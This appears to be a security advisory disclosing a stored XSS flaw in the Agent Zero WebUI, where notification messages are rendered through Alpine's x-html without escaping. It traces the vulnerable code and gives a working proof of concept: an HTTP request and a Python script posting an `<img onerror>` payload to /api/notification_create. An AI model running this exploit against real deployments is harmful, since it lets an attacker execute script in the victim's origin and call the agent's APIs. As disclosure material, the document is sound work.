# Agent Zero notification center stored XSS (notification_create / notify_user → x-html)

## Vulnerability Introduction

Agent Zero's WebUI notification toast renders `message` with `x-html` (`notification-toast-stack.html:39`), while notification writes (`POST /api/notification_create`, the `notify_user` tool, Telegram message preview) and delivery perform no escaping. In the default no-login deployment, an attacker calls `POST /api/notification_create` with a `message` containing `<img onerror=...>`; when the WebUI polls `/api/poll` and pops the toast, `x-html` inserts the message as HTML and the script executes in Agent Zero's origin (observed: `alert('NOTIFY_XSS_OK - stored XSS via notification x-html')`).

**CWE:** CWE-79 · **CVSS 3.1:** 6.1 (`CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N`, default no-login deployment) · **Affected version:** agent0ai/agent-zero @ a6e41ca5330a (main, 2026-11-20) · **Repository:** https://github.com/agent0ai/agent-zero

**Preconditions:** default deployment with no `AUTH_LOGIN` configured; the attacker can reach the Web UI port (default `5000`); a browser has the Agent Zero WebUI open (it polls `/api/poll` and toasts notifications).

## vulnerability analysis

**1. No filtering on write:** `api/notification_create.py:13-55` takes `input["message"]` (and `title`/`detail`) and passes them to `NotificationManager.send_notification()` without any escaping or sanitization; `helpers/notification.py:49-62` `output()` returns `message` as-is.

![api/notification_create.py 11-32 — message = input.get("message", "") used directly](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-f7-create-api.png)

![helpers/notification.py 49-62 — output() returns message as-is](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-f7-output.png)

The other two write sources also pass raw `message`:
- `plugins/_notify_user/tools/notify_user.py:16-44` — `message = self.args.get("message", "")` is passed directly to `add_notification(...)`;
- `plugins/_telegram_integration/helpers/handler.py:236-246` — puts the Telegram user message `preview` into `message` (e.g. `From @user: <preview>`).

![plugins/_notify_user/tools/notify_user.py 16-44 — message stored without escaping](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-f7-notify-tool.png)

**2. Delivery:** the WebUI polls `/api/poll` and receives the state snapshot whose `notifications` contain `message` raw; `notification-store.js` `updateFromPoll()` adds unread notifications to `toastStack`.

**3. Rendered as HTML:** `webui/components/notifications/notification-toast-stack.html:38-39` uses `x-html="toast.message"`; `notification-modal.html:43` uses `x-html="notification.message"`. Alpine's `x-html` is `innerHTML` — `<script>` does not execute, but `<img src=x onerror=...>` does.

![webui/components/notifications/notification-toast-stack.html 32-41 — x-html="toast.message"](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-f7-toast-html.png)

**4. Auth / CSRF:** with no login configured, `requires_auth` passes directly (`helpers/api.py:175-183`); CSRF is not a barrier — `/api/csrf_token` returns a token + session unauthenticated, and normal WebUI usage auto-attaches `X-CSRF-Token`/cookie.

## Vulnerability reproduction

### data packet (POST /api/notification_create stores the XSS notification)

```http
POST /api/notification_create HTTP/1.1
Host: 127.0.0.1:5000
Origin: http://127.0.0.1:5000
Referer: http://127.0.0.1:5000/
Cookie: session=<flask-session>; csrf_token_<runtime_id>=<csrf-token>
X-CSRF-Token: <csrf-token>
Content-Type: application/json

{"type":"info","priority":20,"title":"notify xss alert","message":"<img src=x onerror=\"document.title='NOTIFY_XSS_OK';alert('NOTIFY_XSS_OK - stored XSS via notification x-html')\">","display_time":600}
```

Response HTTP 200:

```json
{"success": true, "notification_id": "4809c8b9-9889-44d4-a707-9e2227534dad",
 "notification": {"no": 0, "type": "info", "priority": 20, "title": "notify xss alert",
   "message": "<img src=x onerror=\"document.title='NOTIFY_XSS_OK';alert('NOTIFY_XSS_OK - stored XSS via notification x-html')\">",
   "display_time": 600, "read": false, ...},
 "message": "Notification created successfully"}
```

![POST /api/notification_create data packet — message stored raw and returned in the response](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-f7-p1-create.png)

After the notification is created, the next `/api/poll` from the browser pops the toast `notify xss alert`; the toast renders `<img src=x onerror=...>` via `x-html` and the `onerror` script runs:

![browser toast rendering message via x-html — bottom-left NOTIFY_XSS_OK marker injected by onerror, bottom-right notification toast](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-f7-notify-xss.png)

![XSS popup — native alert: NOTIFY_XSS_OK - stored XSS via notification x-html (page title also becomes NOTIFY_XSS_OK)](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-f7-alert.png)

### Result

- The notification `notify xss alert` is stored raw and delivered to the WebUI notification list/toast;
- After `x-html` renders `<img src=x onerror=...>`, the script executes: `document.title` becomes `NOTIFY_XSS_OK` and the browser shows the native alert `NOTIFY_XSS_OK - stored XSS via notification x-html`;
- The same-origin script can read the page CSRF token and call Agent Zero APIs (the `x-html`-injected script runs under the `http://127.0.0.1:5000` origin).

### PoC script

```python
import requests

BASE = "http://127.0.0.1:5000"

s = requests.Session()
s.headers.update({"Origin": BASE, "Referer": BASE + "/"})
tok = s.get(BASE + "/api/csrf_token").json()["token"]

payload = (
    "<img src=x onerror=\"document.title='NOTIFY_XSS_OK';"
    "alert('NOTIFY_XSS_OK - stored XSS via notification x-html')\">"
)
r = s.post(
    BASE + "/api/notification_create",
    headers={"X-CSRF-Token": tok, "Content-Type": "application/json"},
    json={"type": "info", "priority": 20, "title": "notify xss alert",
          "message": payload, "display_time": 600},
)
print("create:", r.status_code, r.text[:120])
# Then open http://127.0.0.1:5000/ in a browser (WebUI polls /api/poll -> toast -> x-html -> alert)
```
